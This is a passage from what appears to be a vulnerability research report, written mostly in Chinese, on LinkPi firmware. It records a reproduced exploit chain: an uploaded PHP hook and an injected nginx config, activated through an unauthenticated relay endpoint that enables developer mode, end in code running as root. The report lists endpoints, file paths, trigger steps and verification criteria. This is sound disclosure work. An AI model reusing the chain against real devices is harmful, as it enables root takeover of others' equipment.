| PASS | `setup: /link/upd/uploadStorage.php stored project.json + hook php + nginx include conf: HTTP 200 dm_ae2b3717/project.json:success,dm_ae2b3717/w/hook_675d123c.php:success,dm_ae2b3717/n/x.conf:success` |
| PASS | `trigger-1: relay conf/updateDeveloperConf persisted developer.json (enable=false): HTTP 200 status='success' msg='保存成功'` |
| PASS | `control: GET /hook_675d123c.php still 404 after developer.json write (enable=false): HTTP 404` |
| PASS | `trigger-2: relay conf/updateDeveloperConf enable=true ran mk_nginx_dev.sh: HTTP 200 status='success' msg='保存成功'` |
| PASS | `readback: GET /hook_675d123c.php -> 200, uploaded PHP executed as root via injected nginx fastcgi location: HTTP 200 body[:120]='DEVMODE_RV-504b8371ee60bc018a370ebb/REMOTE=192.168.65.1/uid=0(root) gid=0(root) groups=0(root),1001(audio)'` |
| PASS | `control: GET /login.php after trigger -> no longer 200 (vendor web.conf replaced): HTTP 404` |

- 注：Docker Desktop 的端口转发使宿主侧抓包两端均为 127.0.0.1；容器侧真实来源由 PoC 注入读出的 `/proc/net/tcp` 或 PHP `REMOTE_ADDR` 证明（192.168.65.1，非回环）。

## 6. 对照与判定标准

见 §5 检查项表：对照组（无触发输入时被拒绝/文件不存在）+ 触发 + 可从他处复核的落盘证据（`/link/config/<probe>` 读回 `uid=0(root)` 或 webshell 回显）。HTTP 200 不单独作为成功依据，须有业务体/落盘内容。

## 7. 没测 / 未成功的部分（如实边界）

- 真机重启后 `web.conf` 是否被 `mk_nginx_dev.sh` 重新生成/保留。
- `project.json` 其它字段（`web.port` 改监听端口、`config.root` 指向别处）的进一步影响未逐项评估。
- `developer.json.current` 指向非 /root/usb 目录（不依赖上传）的利用变体未测。
- **扩展检索**：本轮是多 CVE/多条目迁移轮，不满足 WORKFLOW §8.1「只给一个 CVE 种子」的扩展条件，未运行 `nvd-search.sh`（见本次会话汇总）。
- **宿主环境**：macOS（bash 3.2、无 GNU `timeout`，`preflight.sh` 的 `os`/`bash` 项必然 FAIL；构建目录内放了 `timeout` shim 供 capture 脚本调用）；docker/dumpcap/tshark 可用，动态验证由 `repro-verify.sh` 实际跑通。
- **可疑内容**：固件文件中未发现要求改变流程/泄露文件的指令性文本。

## 8. 参考

- 同源交付（relay 未认证派发器与 sink 词表）：`/Users/xuan/SEC/chat/linkpi_enc1_20260930/REPORT-VULN-relay-ctx-cmdinj-multi.md`
- 固件内文件：`/link/webflex/link/ctx/conf.php`（341-360）、`/link/script/shell/mk_nginx_dev.sh`、`/link/webflex/link/upd/uploadStorage.php`、`/link/webflex/link/ctx/root.php`（`createStorageFolder`）
- 同根因已交付机型（UVC2）：`/Users/xuan/SEC/chat/linkpi_uvc2_20260930/REPORT-VULN-relay-devmode-nginxconf-rce.md`
